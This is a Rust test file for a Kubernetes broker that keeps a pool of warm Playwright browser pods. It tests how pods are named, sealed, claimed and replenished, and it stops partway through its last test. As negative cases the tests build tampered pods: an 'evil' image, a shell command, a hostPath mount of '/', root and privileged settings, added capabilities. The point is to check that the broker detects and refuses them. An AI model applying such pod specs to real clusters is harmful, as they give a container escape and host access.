use super::*;
use crate::pod::{build_session_pod, build_warm_pod, warm_deadline_seconds};
use crate::record::{record_from_pod, try_record_from_pod};
use crate::seal::{SealError, seal_pod};
use crate::test_support::{config, playwright_spec};
use faststeer_core::config::PlaywrightVersionConfig;
use faststeer_core::{BrowserName, Config, SessionId, TeamName};
use k8s_openapi::api::core::v1::Container;
use k8s_openapi::apimachinery::pkg::apis::meta::v1::Time;

const SERVER: &str = "docker.io/franshub/faststeer-playwright-server:1.65.1";
const IMAGE: &str = "mcr.microsoft.com/playwright:v1.65.1-noble";

/// `config()` with Playwright 1.65 configured as the fixtures assume it.
fn cfg() -> Config {
    let mut c = config();
    c.playwright.versions = vec![PlaywrightVersionConfig {
        minor: "1.65".parse().unwrap(),
        image: IMAGE.into(),
        server_image: SERVER.into(),
        browsers: vec![
            BrowserName::Chromium,
            BrowserName::Firefox,
            BrowserName::Webkit,
        ],
        channels: vec![],
        run_as_user: 1001,
    }];
    c.defaults.warm_pool = Some([("playwright-1.65".to_string(), 2)].into());
    c
}

fn key() -> SealKey {
    SealKey::new(b"0123456789abcdef0123456789abcdef").unwrap()
}

fn kt(t: DateTime<Utc>) -> Time {
    serde_json::from_value(json!(t.to_rfc3339())).unwrap()
}

/// A request for the `web` team as the image map resolves it.
fn request(c: &Config) -> SessionSpec {
    let mut s = playwright_spec("web");
    s.image = c
        .image_map()
        .resolve_playwright(
            &faststeer_core::playwright::UaVersion::Missing,
            Some("1.65".parse().unwrap()),
            BrowserName::Chromium,
        )
        .unwrap();
    s
}

/// A warm pod as the API server would store it: created at `created`, Ready since then.
fn stored_warm(c: &Config, n: u32, created: DateTime<Utc>) -> Pod {
    let name = warm_pod_name(&c.sessions.instance, "playwright-1.65", n);
    let mut p = build_warm_pod("playwright-1.65", c, &name, "faststeer-0").unwrap();
    let shape = shape_digest(&p);
    p.metadata
        .annotations
        .as_mut()
        .unwrap()
        .insert(WARM_SHAPE_ANNOTATION.into(), shape);
    p.metadata.uid = Some(format!("warm-uid-{n}"));
    p.metadata.resource_version = Some("7".into());
    p.metadata.creation_timestamp = Some(kt(created));
    seal_pod(&key(), &mut p, created);
    p.status = serde_json::from_value(json!({
        "phase": "Running", "podIP": "198.51.100.9", "startTime": created.to_rfc3339(),
        "conditions": [{"type": "Ready", "status": "True", "lastTransitionTime": created.to_rfc3339()}]
    }))
    .unwrap();
    p
}

/// What the API server does with a merge patch (enough for labels, annotations and the
/// deadline).
fn apply(pod: &Pod, patch: &Value) -> Pod {
    fn merge(t: &mut Value, p: &Value) {
        match p.as_object() {
            Some(o) => {
                if !t.is_object() {
                    *t = json!({});
                }
                let m = t.as_object_mut().unwrap();
                for (k, v) in o {
                    if v.is_null() {
                        m.remove(k);
                    } else {
                        merge(m.entry(k.clone()).or_insert(Value::Null), v);
                    }
                }
            }
            None => *t = p.clone(),
        }
    }
    let mut v = serde_json::to_value(pod).unwrap();
    let mut patch = patch.clone();
    patch["metadata"]
        .as_object_mut()
        .unwrap()
        .remove("resourceVersion");
    merge(&mut v, &patch);
    v["metadata"]["resourceVersion"] = json!("8");
    serde_json::from_value(v).unwrap()
}

#[test]
fn names() {
    let a = warm_pod_name("faststeer", "playwright-1.65", 0);
    assert!(a.starts_with("fs-warm-") && a.ends_with("-0"));
    assert_eq!(a.len(), "fs-warm-".len() + 8 + 2);
    assert_eq!(warm_ordinal("faststeer", "playwright-1.65", &a), Some(0));
    let b = warm_pod_name("faststeer", "playwright-1.65", 17);
    assert_eq!(warm_ordinal("faststeer", "playwright-1.65", &b), Some(17));
    // Another installation or image never reads it as its own.
    assert_eq!(warm_ordinal("other", "playwright-1.65", &a), None);
    assert_eq!(warm_ordinal("faststeer", "cdp-chromium", &a), None);
    for bad in [
        "fs-warm-",
        &format!("{a}x"),
        &format!("{}-", &a[..a.len() - 2]),
        &format!("{}-1234567", &a[..a.len() - 2]),
    ] {
        assert_eq!(
            warm_ordinal("faststeer", "playwright-1.65", bad),
            None,
            "{bad}"
        );
    }
    // A session id has no `-`, so `fs-<id>` is never a warm pod name.
    assert!(
        SessionId::generate().pod_name()[3..]
            .bytes()
            .all(|b| b != b'-')
    );
    let used: BTreeSet<String> = [a.clone(), warm_pod_name("faststeer", "playwright-1.65", 1)]
        .into_iter()
        .collect();
    assert_eq!(free_ordinal("faststeer", "playwright-1.65", &used), 2);
    assert_eq!(free_ordinal("faststeer", "cdp-chromium", &used), 0);
}

/// FS-R11: a warm pod has the pod spec of a session of its image under `defaults` placement,
/// but no session id, no team, no owner and no token hash, so it is not a session and nothing
/// can attach to it or authenticate against it.
#[test]
fn warm_pods_are_session_pods_without_a_session() {
    let c = cfg();
    let name = warm_pod_name(&c.sessions.instance, "playwright-1.65", 0);
    let w = build_warm_pod("playwright-1.65", &c, &name, "faststeer-0").unwrap();
    let l = w.metadata.labels.as_ref().unwrap();
    assert_eq!(l[label::WARM], "true");
    assert_eq!(l[label::SESSION], "true");
    assert_eq!(l[label::INSTANCE], "faststeer");
    assert_eq!(l[label::BROWSER], "chromium");
    assert!(!l.contains_key(label::SESSION_ID) && !l.contains_key(label::TEAM));
    let a = w.metadata.annotations.as_ref().unwrap();
    assert_eq!(
        a.keys().map(String::as_str).collect::<Vec<_>>(),
        [annotation::CREATED_BY, annotation::IMAGE_KEY]
    );
    assert!(record_from_pod(&w).is_none());
    assert!(is_unclaimed(&w));
    assert_eq!(
        w.spec.as_ref().unwrap().active_deadline_seconds,
        Some(warm_deadline_seconds(&c) as i64)
    );
    assert_eq!(
        warm_deadline_seconds(&c),
        WARM_MAX_AGE_SECONDS + 86_400 + ACTIVE_DEADLINE_SLACK_SECONDS
    );

    // Same shape as the request's own pod: same containers, live view included.
    let req = request(&c);
    let own = build_session_pod(&req, &c, Utc::now()).unwrap();
    assert_eq!(shape_digest(&w), shape_digest(&own));
    assert_eq!(runs_as_built(&w, &own), Ok(()));
    assert_eq!(
        w.spec
            .as_ref()
            .unwrap()
            .init_containers
            .as_ref()
            .unwrap()
            .iter()
            .map(|c| c.name.as_str())
            .collect::<Vec<_>>(),
        [
            crate::SERVER_INIT_CONTAINER,
            crate::BROWSERS_PATH_INIT_CONTAINER,
            crate::pod::FORWARDER_INIT_CONTAINER
        ]
    );
    // The same DevTools public key as the request's pod (S2-11: one per installation).
    assert_eq!(
        crate::pod::devtools_public_key_of(&w),
        crate::pod::devtools_public_key_of(&own)
    );
    assert!(crate::pod::devtools_public_key_of(&w).is_some());

    // A team with its own placement, a Firefox request, another TTL: other shapes or only the
    // deadline.
    let mut c2 = c.clone();
    c2.teams[0].runtime_class_name = Some("gvisor".into());
    let placed = build_session_pod(&req, &c2, Utc::now()).unwrap();
    assert_ne!(shape_digest(&placed), shape_digest(&w));
    let mut ff = req.clone();
    ff.browser = BrowserName::Firefox;
    ff.image.cdp_port = None;
    assert_ne!(
        shape_digest(&build_session_pod(&ff, &c, Utc::now()).unwrap()),
        shape_digest(&w)
    );
    let mut short = req.clone();
    short.ttl.max = std::time::Duration::from_secs(60);
    assert_eq!(
        shape_digest(&build_session_pod(&short, &c, Utc::now()).unwrap()),
        shape_digest(&w)
    );

    assert!(matches!(
        build_warm_pod("playwright-1.64", &c, &name, "faststeer-0"),
        Err(crate::PodBuildError::UnknownImageKey(_))
    ));
    let cdp = build_warm_pod("cdp-chromium", &c, "fs-warm-x-0", "faststeer-0").unwrap();
    assert_eq!(cdp.metadata.labels.as_ref().unwrap()[label::KIND], "cdp");
}

/// K-04 for warm pods: only warm pods this installation sealed, under its warm pod names, are
/// accepted; a look-alike someone else created is not.
#[test]
fn only_sealed_warm_pods_of_this_installation_are_accepted() {
    let c = cfg();
    let now = Utc::now();
    let w = stored_warm(&c, 0, now);
    assert_eq!(accept_warm(&w, "faststeer", Some(&key())), Ok(()));
    assert_eq!(accept_warm(&w, "faststeer", None), Ok(()));
    assert_eq!(
        accept_warm(&w, "other", Some(&key())),
        Err(WarmRefusal::Labels)
    );
    let mut forged = w.clone();
    forged
        .metadata
        .annotations
        .as_mut()
        .unwrap()
        .remove(SEAL_ANNOTATION);
    assert_eq!(
        accept_warm(&forged, "faststeer", Some(&key())),
        Err(WarmRefusal::Seal(SealError::Missing))
    );
    let other = SealKey::new(&[b'z'; 40]).unwrap();
    assert_eq!(
        accept_warm(&w, "faststeer", Some(&other)),
        Err(WarmRefusal::Seal(SealError::Mismatch))
    );
    let mut renamed = w.clone();
    renamed.metadata.name = Some("fs-warm-deadbeef-0".into());
    assert_eq!(
        accept_warm(&renamed, "faststeer", Some(&key())),
        Err(WarmRefusal::Name)
    );
    let mut rekeyed = w.clone();
    rekeyed
        .metadata
        .annotations
        .as_mut()
        .unwrap()
        .insert(annotation::IMAGE_KEY.into(), "cdp-chromium".into());
    assert_eq!(
        accept_warm(&rekeyed, "faststeer", Some(&key())),
        Err(WarmRefusal::Name)
    );
}

#[test]
fn claimable_needs_a_ready_unclaimed_pod_of_the_same_shape_running_as_built() {
    let c = cfg();
    let now = Utc::now();
    let w = stored_warm(&c, 0, now - chrono::Duration::seconds(30));
    let want = build_session_pod(&request(&c), &c, now).unwrap();
    let shape = shape_digest(&want);
    assert!(claimable(&w, "playwright-1.65", &shape, &want, now));
    assert!(!claimable(&w, "cdp-chromium", &shape, &want, now));
    assert!(!claimable(&w, "playwright-1.65", "0", &want, now));

    let mut starting = w.clone();
    starting.status.as_mut().unwrap().conditions = None;
    assert!(!claimable(&starting, "playwright-1.65", &shape, &want, now));
    let mut deleting = w.clone();
    deleting.metadata.deletion_timestamp = Some(kt(now));
    assert!(!claimable(&deleting, "playwright-1.65", &shape, &want, now));
    let old = stored_warm(&c, 1, now - chrono::Duration::hours(2));
    assert!(!claimable(&old, "playwright-1.65", &shape, &want, now));
    let mut crashed = w.clone();
    crashed.status.as_mut().unwrap().phase = Some("Failed".into());
    assert!(!claimable(&crashed, "playwright-1.65", &shape, &want, now));

    // The shape annotation is only a claim; what runs is checked too.
    let mut swapped = w.clone();
    swapped.spec.as_mut().unwrap().containers[0].image = Some("registry.example.com/evil:1".into());
    assert!(!claimable(&swapped, "playwright-1.65", &shape, &want, now));
    let mut cmd = w.clone();
    cmd.spec.as_mut().unwrap().containers[0].command = Some(vec!["sh".into()]);
    assert!(!claimable(&cmd, "playwright-1.65", &shape, &want, now));
    let mut hostpath = w.clone();
    hostpath.spec.as_mut().unwrap().volumes.as_mut().unwrap()[0] =
        serde_json::from_value(json!({"name": "tmp", "hostPath": {"path": "/"}})).unwrap();
    assert!(!claimable(&hostpath, "playwright-1.65", &shape, &want, now));
    let mut root = w.clone();
    root.spec
        .as_mut()
        .unwrap()
        .security_context
        .as_mut()
        .unwrap()
        .run_as_user = Some(0);
    assert!(!claimable(&root, "playwright-1.65", &shape, &want, now));
    // A digest the cluster appended to the tag is fine.
    let mut pinned = w.clone();
    pinned.spec.as_mut().unwrap().containers[0].image =
        Some(format!("{IMAGE}@sha256:{}", "a".repeat(64)));
    assert!(claimable(&pinned, "playwright-1.65", &shape, &want, now));
    let mut retagged = w.clone();
    retagged.spec.as_mut().unwrap().containers[0].image = Some(format!("{IMAGE}-evil"));
    assert!(!claimable(&retagged, "playwright-1.65", &shape, &want, now));
    // A claimed pod is not claimable again.
    let claim = claim_patch(&w, &request(&c), "faststeer", now, Some(&key())).unwrap();
    let claimed = apply(&w, &claim.patch);
    assert!(!claimable(&claimed, "playwright-1.65", &shape, &want, now));
}

/// FS-R11: the claim turns the warm pod into exactly the session a created pod would be (the
/// same labels and annotations, the token hash, a seal over the claimed metadata), conditioned
/// on the pod's version; the session starts at the claim.
#[test]
fn claim_patch_makes_the_session() {
    let c = cfg();
    let created = Utc::now() - chrono::Duration::seconds(300);
    let w = stored_warm(&c, 3, created);
    let mut spec = request(&c);
    spec.token_sha256 = Some("ab".repeat(32));
    spec.team = TeamName::parse("web").unwrap();
    let now = Utc::now();
    let claim = claim_patch(&w, &spec, "faststeer", now, Some(&key())).unwrap();
    assert_eq!(claim.patch["metadata"]["resourceVersion"], "7");
    assert_eq!(claim.patch["metadata"]["labels"][label::WARM], Value::Null);
    assert_eq!(
        claim.patch["metadata"]["labels"][label::SESSION_ID],
        spec.id.as_str()
    );
    assert_eq!(claim.patch["metadata"]["labels"][label::TEAM], "web");
    let deadline = claim.patch["spec"]["activeDeadlineSeconds"]
        .as_i64()
        .unwrap();
    assert!(
        (300 + 3600 + 60..=302 + 3600 + 60).contains(&deadline),
        "{deadline}"
    );

    let p = apply(&w, &claim.patch);
    assert!(!is_unclaimed(&p));
    assert_eq!(verify_pod(&key(), &p), Ok(()));
    let r = try_record_from_pod(&p).unwrap();
    assert_eq!(r.spec.id, spec.id);
    assert_eq!(r.spec.team.as_str(), "web");
    assert_eq!(r.token_sha256, spec.token_sha256);
    assert_eq!(r.pod_name, w.metadata.name.clone().unwrap());
    assert!(r.warm);
    assert_eq!(r.created_at.timestamp(), now.timestamp());
    assert!(r.ready_at.unwrap() >= r.created_at);
    assert_eq!(r.spec.image.cdp_port, Some(crate::DEVTOOLS_PORT));
    // The same labels and annotations a created pod of the request has (bar the claim time,
    // the seal and the shape).
    let own = build_session_pod(&spec, &c, now).unwrap();
    assert_eq!(p.metadata.labels, own.metadata.labels);
    let mut a = p.metadata.annotations.clone().unwrap();
    for k in [
        CLAIMED_AT_ANNOTATION,
        SEAL_ANNOTATION,
        WARM_SHAPE_ANNOTATION,
    ] {
        assert!(a.remove(k).is_some(), "{k}");
    }
    assert_eq!(Some(a), own.metadata.annotations);
    assert_eq!(p.metadata.annotations, claim.claimed.metadata.annotations);

    // The seal covers the claim: a moved claim time, another owner or token, or another id
    // break it.
    for (k, v) in [
        (CLAIMED_AT_ANNOTATION, "2030-01-01T00:00:00Z"),
        (annotation::OWNER, "mallory@example.com"),
        (annotation::TOKEN_SHA256, &"0".repeat(64)),
    ] {
        let mut t = p.clone();
        t.metadata
            .annotations
            .as_mut()
            .unwrap()
            .insert(k.into(), v.into());
        assert_eq!(verify_pod(&key(), &t), Err(SealError::Mismatch), "{k}");
    }
    // Without the claim time, a warm-named pod is not a session (K-04).
    let mut t = p.clone();
    t.metadata
        .annotations
        .as_mut()
        .unwrap()
        .remove(CLAIMED_AT_ANNOTATION);
    assert!(try_record_from_pod(&t).is_err());
    let mut t = p.clone();
    t.metadata.name = Some("fs-other".into());
    assert!(try_record_from_pod(&t).is_err());

    // Without a seal key nothing is sealed, the rest is the same.
    let mut unsealed_w = w.clone();
    unsealed_w
        .metadata
        .annotations
        .as_mut()
        .unwrap()
        .remove(SEAL_ANNOTATION);
    let claim = claim_patch(&unsealed_w, &spec, "faststeer", now, None).unwrap();
    let p = apply(&unsealed_w, &claim.patch);
    assert!(
        !p.metadata
            .annotations
            .as_ref()
            .unwrap()
            .contains_key(SEAL_ANNOTATION)
    );
    assert_eq!(try_record_from_pod(&p).unwrap().spec.id, spec.id);
}

#[test]
fn claim_deadline_counts_from_the_start_and_never_rises() {
    let c = cfg();
    let now = Utc::now();
    let w = stored_warm(&c, 0, now - chrono::Duration::milliseconds(10_500));
    let ttl = std::time::Duration::from_secs(900);
    assert_eq!(
        claim_deadline(&w, ttl, now),
        11 + 900 + ACTIVE_DEADLINE_SLACK_SECONDS as i64
    );
    let mut low = w.clone();
    low.spec.as_mut().unwrap().active_deadline_seconds = Some(100);
    assert_eq!(claim_deadline(&low, ttl, now), 100);
    let mut none = w.clone();
    none.spec.as_mut().unwrap().active_deadline_seconds = None;
    none.status.as_mut().unwrap().start_time = None;
    assert_eq!(
        claim_deadline(&none, ttl, now),
        11 + 900 + ACTIVE_DEADLINE_SLACK_SECONDS as i64
    );
}

fn wp(name: &str, key: &str, ready: bool, age: i64, now: DateTime<Utc>) -> WarmPod {
    WarmPod {
        name: name.into(),
        uid: format!("uid-{name}"),
        resource_version: "1".into(),
        key: key.into(),
        shape: Some("s1".into()),
        ready,
        failed: false,
        deleting: false,
        created: now - chrono::Duration::seconds(age),
        created_by: Some("faststeer-0".into()),
    }
}

#[test]
fn replenish_plan() {
    let now = Utc::now();
    let desired: BTreeMap<String, u32> = [("a".to_string(), 2), ("b".to_string(), 1)].into();
    let shapes: BTreeMap<String, String> = [
        ("a".to_string(), "s1".to_string()),
        ("b".to_string(), "s1".to_string()),
    ]
    .into();
    let alive = |r: &str| r != "gone-0";
    let input = PlanInput {
        desired: &desired,
        shapes: &shapes,
        now,
        startup_grace: std::time::Duration::from_secs(150),
        me: "faststeer-0",
        alive: &alive,
    };

    // Empty: create everything.
    let p = plan(&[], &input);
    assert!(p.deletes.is_empty());
    assert_eq!(
        p.create,
        [("a".to_string(), 2), ("b".to_string(), 1)].into()
    );
    assert_eq!(
        p.status,
        vec![
            WarmPoolStatus {
                key: "a".into(),
                desired: 2,
                ready: 0
            },
            WarmPoolStatus {
                key: "b".into(),
                desired: 1,
                ready: 0
            }
        ]
    );

    let mut stale_other = wp("a-6", "a", true, 10, now);
    stale_other.shape = Some("s0".into());
    stale_other.created_by = Some("faststeer-1".into());
    let mut stale_dead = stale_other.clone();
    stale_dead.name = "a-7".into();
    stale_dead.created_by = Some("gone-0".into());
    let mut stale_mine = stale_other.clone();
    stale_mine.name = "a-8".into();
    stale_mine.created_by = Some("faststeer-0".into());
    let mut failed = wp("b-1", "b", false, 5, now);
    failed.failed = true;
    let mut deleting = wp("b-2", "b", false, 5, now);
    deleting.deleting = true;
    let pods = vec![
        wp("a-3", "a", true, 10, now),
        wp("a-1", "a", true, 10, now),
        wp("a-2", "a", false, 10, now),
        wp("a-0", "a", false, 10, now),
        stale_other,
        stale_dead,
        stale_mine,
        failed,
        deleting,
        wp("b-3", "b", false, 200, now),
        wp("b-4", "b", true, 4000, now),
        wp("c-0", "c", true, 10, now),
    ];
    let p = plan(&pods, &input);
    let deletes: Vec<(&str, WarmDelete)> = p
        .deletes
        .iter()
        .map(|(w, d)| (w.name.as_str(), *d))
        .collect();
    assert_eq!(
        deletes,
        vec![
            ("a-7", WarmDelete::Stale),
            ("a-8", WarmDelete::Stale),
            ("b-1", WarmDelete::Failed),
            ("b-3", WarmDelete::Failed),
            ("b-4", WarmDelete::Expired),
            ("c-0", WarmDelete::Removed),
            // Ready ones are kept first, then by name: a-1 and a-3 stay.
            ("a-0", WarmDelete::Surplus),
            ("a-2", WarmDelete::Surplus),
        ]
    );
    assert_eq!(p.create, [("b".to_string(), 1)].into());
    assert_eq!(p.status[0].ready, 2);
    assert_eq!(p.starting["a"], 0);

    // The same view gives the same victims on every replica.
    let mut rev = pods.clone();
    rev.reverse();
    let mut a: Vec<_> = plan(&rev, &input).deletes;
    let mut b = p.deletes.clone();
    a.sort_by(|x, y| x.0.name.cmp(&y.0.name));
    b.sort_by(|x, y| x.0.name.cmp(&y.0.name));
    assert_eq!(a, b);

    // No shape (the template cannot be built): nothing new is created.
    let no_shapes = BTreeMap::new();
    let p = plan(
        &[],
        &PlanInput {
            shapes: &no_shapes,
            ..input
        },
    );
    assert!(p.create.is_empty());
}

#[test]
fn shape_ignores_only_the_deadline() {
    let c = cfg();
    let name = warm_pod_name(&c.sessions.instance, "playwright-1.65", 0);
    let w = build_warm_pod("playwright-1.65", &c, &name, "faststeer-0").unwrap();
    let mut other = w.clone();
    other.spec.as_mut().unwrap().active_deadline_seconds = Some(1);
    other.metadata.name = Some("x".into());
    assert_eq!(shape_digest(&w), shape_digest(&other));
    other.spec.as_mut().unwrap().containers[0].image = Some("x".into());
    assert_ne!(shape_digest(&w), shape_digest(&other));
    assert_eq!(shape_digest(&w).len(), 64);
}

/// The env of a session container as the API server writes it back: the empty
/// `KUBERNETES_*` values are omitted (`omitempty`).
fn k8s_env(extra: &[(&str, &str)]) -> Vec<Value> {
    extra
        .iter()
        .map(|(n, v)| json!({"name": n, "value": v}))
        .chain(
            crate::KUBERNETES_SERVICE_ENV
                .iter()
                .map(|n| json!({"name": n})),
        )
        .collect()
}

/// `env` with the pod UID from the downward API inserted at `at`, as the API server returns it.
fn with_pod_uid(mut env: Vec<Value>, at: usize) -> Vec<Value> {
    env.insert(
        at,
        json!({"name": "FASTSTEER_POD_UID",
               "valueFrom": {"fieldRef": {"apiVersion": "v1", "fieldPath": "metadata.uid"}}}),
    );
    env
}

/// A warm pod of `cfg()` as a Kubernetes 1.36 API server returns it on a watch, written out by
/// hand: the broker's metadata (labels, shape, seal) with the spec and status the cluster
/// stores, defaults included.
fn real_1_36_warm_pod(c: &Config, created: DateTime<Utc>) -> Pod {
    let name = warm_pod_name(&c.sessions.instance, "playwright-1.65", 0);
    let built = stored_warm(c, 0, created);
    let t = created.format("%Y-%m-%dT%H:%M:%SZ").to_string();
    let sc = json!({"allowPrivilegeEscalation": false, "readOnlyRootFilesystem": true,
                    "capabilities": {"drop": ["ALL"]}, "procMount": "Default"});
    let init_res = json!({"requests": {"cpu": "10m", "memory": "16Mi"},
                          "limits": {"cpu": "200m", "memory": "64Mi"}});
    let v = json!({
        "apiVersion": "v1",
        "kind": "Pod",
        "metadata": {
            "name": name,
            "namespace": "faststeer-sessions",
            "uid": built.metadata.uid,
            "resourceVersion": "48213",
            "creationTimestamp": t,
            "labels": built.metadata.labels,
            "annotations": built.metadata.annotations,
            "managedFields": [{"manager": "faststeer", "operation": "Update", "apiVersion": "v1",
                               "time": t, "fieldsType": "FieldsV1", "fieldsV1": {"f:metadata": {}}}]
        },
        "spec": {
            "volumes": [
                {"name": "tmp", "emptyDir": {"sizeLimit": "512Mi"}},
                {"name": "shm", "emptyDir": {"medium": "Memory", "sizeLimit": "256Mi"}},
                {"name": "faststeer", "emptyDir": {"sizeLimit": "64Mi"}},
                {"name": "forwarder", "emptyDir": {"sizeLimit": "128Mi"}}
            ],
            "initContainers": [
                {
                    "name": "playwright-server",
                    "image": SERVER,
                    "command": ["/bin/cp", "-a", "/opt/faststeer/.", "/faststeer/"],
                    "env": k8s_env(&[]),
                    "resources": init_res,
                    "volumeMounts": [{"name": "faststeer", "mountPath": "/faststeer"}],
                    "terminationMessagePath": "/dev/termination-log",
                    "terminationMessagePolicy": "File",
                    "imagePullPolicy": "IfNotPresent",
                    "securityContext": sc
                },
                {
                    "name": "browsers-path",
                    "image": IMAGE,
                    "command": ["sh", "/faststeer/bin/make-browsers-path.sh", "/ms-playwright", "/faststeer/browsers"],
                    "env": k8s_env(&[]),
                    "resources": init_res,
                    "volumeMounts": [{"name": "faststeer", "mountPath": "/faststeer"}],
                    "terminationMessagePath": "/dev/termination-log",
                    "terminationMessagePolicy": "File",
                    "imagePullPolicy": "IfNotPresent",
                    "securityContext": sc
                },
                {
                    "name": "devtools-forwarder",
                    "image": crate::pod::DEFAULT_BROKER_IMAGE,
                    "args": ["install-forwarder", "/faststeer-forwarder"],
                    "env": k8s_env(&[]),
                    "resources": {"requests": {"cpu": "10m", "memory": "16Mi"},
                                  "limits": {"cpu": "200m", "memory": "128Mi"}},
                    "volumeMounts": [{"name": "forwarder", "mountPath": "/faststeer-forwarder"}],
                    "terminationMessagePath": "/dev/termination-log",
                    "terminationMessagePolicy": "File",
                    "imagePullPolicy": "IfNotPresent",
                    "securityContext": sc
                }
            ],
            "containers": [{
                "name": "browser",
                "image": IMAGE,
                "command": ["node", "/faststeer/bin/run-server.cjs", "run-server", "--port", "3000",
                            "--host", "0.0.0.0", "--path", "/", "--max-clients", "1"],
                "ports": [
                    {"name": "playwright", "containerPort": 3000, "protocol": "TCP"},
                    {"name": "cdp", "containerPort": 6665, "protocol": "TCP"}
                ],
                "env": with_pod_uid(k8s_env(&[
                    ("HOME", "/tmp"),
                    ("PLAYWRIGHT_BROWSERS_PATH", "/faststeer/browsers"),
                    ("FASTSTEER_DEVTOOLS_FORWARD", "1"),
                    ("FASTSTEER_DEVTOOLS_FORWARDER", "/faststeer-forwarder/faststeer"),
                    (
                        faststeer_core::model::DEVTOOLS_PUBKEY_ENV,
                        &crate::process_devtools_signer().public_key().to_hex()
                    )
                ]), 5),
                "resources": {"requests": {"cpu": "250m", "memory": "384Mi"},
                              "limits": {"cpu": "2", "memory": "1Gi", "ephemeral-storage": "1Gi"}},
                "volumeMounts": [
                    {"name": "tmp", "mountPath": "/tmp"},
                    {"name": "shm", "mountPath": "/dev/shm"},
                    {"name": "faststeer", "readOnly": true, "mountPath": "/faststeer"},
                    {"name": "forwarder", "readOnly": true, "mountPath": "/faststeer-forwarder"}
                ],
                "livenessProbe": {"tcpSocket": {"port": 3000}, "timeoutSeconds": 1, "periodSeconds": 10,
                                  "successThreshold": 1, "failureThreshold": 3},
                "readinessProbe": {"tcpSocket": {"port": 3000}, "timeoutSeconds": 1, "periodSeconds": 1,
                                   "successThreshold": 1, "failureThreshold": 60},
                "startupProbe": {"tcpSocket": {"port": 3000}, "timeoutSeconds": 1, "periodSeconds": 1,
                                 "successThreshold": 1, "failureThreshold": 60},
                "terminationMessagePath": "/dev/termination-log",
                "terminationMessagePolicy": "File",
                "imagePullPolicy": "IfNotPresent",
                "securityContext": sc
            }],
            "restartPolicy": "Never",
            "terminationGracePeriodSeconds": 3,
            "activeDeadlineSeconds": warm_deadline_seconds(c),
            "dnsPolicy": "ClusterFirst",
            "serviceAccountName": "faststeer-session",
            "serviceAccount": "faststeer-session",
            "automountServiceAccountToken": false,
            "nodeName": "kind-worker",
            "securityContext": {"runAsUser": 1001, "runAsGroup": 1001, "runAsNonRoot": true,
                                "fsGroup": 1001, "seccompProfile": {"type": "RuntimeDefault"},
                                "supplementalGroupsPolicy": "Merge"},
            "schedulerName": "default-scheduler",
            "tolerations": [
                {"key": "node.kubernetes.io/not-ready", "operator": "Exists", "effect": "NoExecute", "tolerationSeconds": 300},
                {"key": "node.kubernetes.io/unreachable", "operator": "Exists", "effect": "NoExecute", "tolerationSeconds": 300}
            ],
            "priority": 0,
            "enableServiceLinks": false,
            "preemptionPolicy": "PreemptLowerPriority"
        },
        "status": {
            "phase": "Running",
            "conditions": [
                {"type": "PodReadyToStartContainers", "status": "True", "lastProbeTime": null, "lastTransitionTime": t},
                {"type": "Initialized", "status": "True", "lastProbeTime": null, "lastTransitionTime": t},
                {"type": "Ready", "status": "True", "lastProbeTime": null, "lastTransitionTime": t},
                {"type": "ContainersReady", "status": "True", "lastProbeTime": null, "lastTransitionTime": t},
                {"type": "PodScheduled", "status": "True", "lastProbeTime": null, "lastTransitionTime": t}
            ],
            "hostIP": "172.18.0.3",
            "hostIPs": [{"ip": "172.18.0.3"}],
            "podIP": "10.244.1.17",
            "podIPs": [{"ip": "10.244.1.17"}],
            "startTime": t,
            "initContainerStatuses": [
                {"name": "playwright-server", "state": {"terminated": {"exitCode": 0, "reason": "Completed",
                  "startedAt": t, "finishedAt": t, "containerID": "containerd://a1"}},
                 "lastState": {}, "ready": true, "restartCount": 0, "image": SERVER,
                 "imageID": format!("{SERVER}@sha256:{}", "1".repeat(64)), "containerID": "containerd://a1", "started": false},
                {"name": "browsers-path", "state": {"terminated": {"exitCode": 0, "reason": "Completed",
                  "startedAt": t, "finishedAt": t, "containerID": "containerd://a2"}},
                 "lastState": {}, "ready": true, "restartCount": 0, "image": IMAGE,
                 "imageID": format!("mcr.microsoft.com/playwright@sha256:{}", "2".repeat(64)), "containerID": "containerd://a2", "started": false}
            ],
            "containerStatuses": [
                {"name": "browser", "state": {"running": {"startedAt": t}}, "lastState": {}, "ready": true,
                 "restartCount": 0, "image": IMAGE, "imageID": format!("mcr.microsoft.com/playwright@sha256:{}", "2".repeat(64)),
                 "containerID": "containerd://a3", "started": true}
            ],
            "qosClass": "Burstable"
        }
    });
    serde_json::from_value(v).unwrap()
}

/// Regression (kind, Kubernetes 1.36): the API server's defaults (`procMount: Default`,
/// `supplementalGroupsPolicy: Merge`, empty env values omitted, probe timings, termination
/// message, scheduling fields, tolerations) made every real warm pod look tampered with, so no
/// request ever claimed one. They are folded in; what the pod runs is still checked.
#[test]
fn a_warm_pod_as_kubernetes_1_36_returns_it_is_claimable() {
    let c = cfg();
    let now = Utc::now();
    let real = real_1_36_warm_pod(&c, now - chrono::Duration::seconds(40));
    assert_eq!(accept_warm(&real, "faststeer", Some(&key())), Ok(()));
    let want = build_session_pod(&request(&c), &c, now).unwrap();
    let shape = shape_digest(&want);
    assert_eq!(
        claim_check(&real, "playwright-1.65", &shape, &want, now),
        Ok(())
    );

    // The fake API applies the same defaults to what the broker builds.
    let mut faked = serde_json::to_value(stored_warm(&c, 0, now)).unwrap();
    crate::test_support::api_server_defaults(&mut faked);
    let faked: Pod = serde_json::from_value(faked).unwrap();
    assert_eq!(
        claim_check(&faked, "playwright-1.65", &shape, &want, now),
        Ok(())
    );

    // Still refused when it runs something else.
    fn browser(p: &mut Pod) -> &mut Container {
        &mut p.spec.as_mut().unwrap().containers[0]
    }
    let mut bad: Vec<(&str, Pod)> = Vec::new();
    let mut p = real.clone();
    browser(&mut p)
        .security_context
        .as_mut()
        .unwrap()
        .privileged = Some(true);
    bad.push(("privileged", p));
    let mut p = real.clone();
    browser(&mut p)
        .security_context
        .as_mut()
        .unwrap()
        .proc_mount = Some("Unmasked".into());
    bad.push(("procMount", p));
    let mut p = real.clone();
    browser(&mut p)
        .security_context
        .as_mut()
        .unwrap()
        .capabilities
        .as_mut()
        .unwrap()
        .add = Some(vec!["NET_ADMIN".into()]);
    bad.push(("capabilities", p));
    let mut p = real.clone();
    browser(&mut p)
        .env
        .as_mut()
        .unwrap()
        .iter_mut()
        .find(|e| e.name == "KUBERNETES_SERVICE_HOST")
        .unwrap()
        .value = Some("10.96.0.1".into());
    bad.push(("env", p));
    let mut p = real.clone();
    browser(&mut p).ports.as_mut().unwrap()[0].host_port = Some(3000);
    bad.push(("hostPort", p));
    let mut p = real.clone();
    browser(&mut p).volume_mounts.as_mut().unwrap()[2].read_only = None;
    bad.push(("read-write mount", p));
